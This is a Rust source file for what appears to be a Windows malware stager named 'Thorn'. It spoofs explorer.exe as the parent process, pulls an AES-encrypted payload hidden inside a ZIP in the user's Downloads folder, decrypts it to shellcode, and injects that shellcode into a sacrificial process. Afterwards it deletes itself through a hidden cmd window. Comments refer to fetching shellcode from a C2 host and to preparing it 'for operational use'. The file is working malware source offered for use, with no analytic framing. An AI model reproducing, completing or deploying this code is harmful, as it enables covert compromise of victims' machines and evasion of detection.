mod config;
mod dynload;
mod injection;
mod ppid_spoof;
mod utils;

use aes::Aes256;
use cbc::cipher::{block_padding::Pkcs7, BlockDecryptMut, KeyIvInit};
use std::os::windows::process::CommandExt;

type Aes256CbcDec = cbc::Decryptor<Aes256>;
const CREATE_NO_WINDOW: u32 = 0x0800_0000;

fn self_delete() {
    if let Ok(path) = std::env::current_exe() {
        let cmd = format!("ping -n 3 127.0.0.1 >nul && del /f /q \"{}\"", path.display());
        let _ = std::process::Command::new("cmd")
            .args(["/c", &cmd])
            .creation_flags(CREATE_NO_WINDOW)
            .spawn();
    }
}

fn main() {
    // Stage 1: Find a benign parent process to spoof (explorer.exe)
    let parent_pid = match ppid_spoof::find_pid("explorer.exe") {
        Some(pid) => pid,
        None => return,
    };

    // Stage 2: Fetch shellcode from Thorn at runtime.
    // Format: https://<thorn-host>:1337/api/shellcode/<id>
    // Find the ZIP in %USERPROFILE%\Downloads
    let downloads = match std::env::var("USERPROFILE") {
        Ok(p) => std::path::PathBuf::from(p).join("Downloads"),
        Err(_) => return,
    };

    let zip_path = match std::fs::read_dir(&downloads).ok().and_then(|entries| {
        entries
            .filter_map(|e| e.ok())
            .map(|e| e.path())
            .find(|p| p.extension().and_then(|x| x.to_str()) == Some("zip"))
    }) {
        Some(p) => p,
        None => return,
    };

    let zip_bytes = match std::fs::read(&zip_path) {
        Ok(b) => b,
        Err(_) => return,
    };

    const MAGIC: &[u8] = b"THORNPLD";
    let pos = match zip_bytes.windows(8).position(|w| w == MAGIC) {
        Some(p) => p,
        None => return,
    };

    let len = u32::from_le_bytes(zip_bytes[pos+8..pos+12].try_into().unwrap_or([0;4])) as usize;
    let encrypted = &zip_bytes[pos+12..pos+12+len];
    let (key, iv) = unsafe { (config::STAGER_CONFIG.key(), config::STAGER_CONFIG.iv()) };
    let mut dec_buf = encrypted.to_vec();
    let shellcode = match Aes256CbcDec::new(key.into(), iv.into())
        .decrypt_padded_mut::<Pkcs7>(&mut dec_buf)
    {
        Ok(sc)  => sc.to_vec(),
        Err(_)  => return,
    };

    // Stage 3: Spawn sacrificial process with spoofed parent, inject shellcode
    if let Err(e) = injection::inject(parent_pid, &shellcode) {
        // Silently swallow errors in production.
        // Logging only during dev — remove before operational use.
        let _ = e;
    }

    self_delete();
}
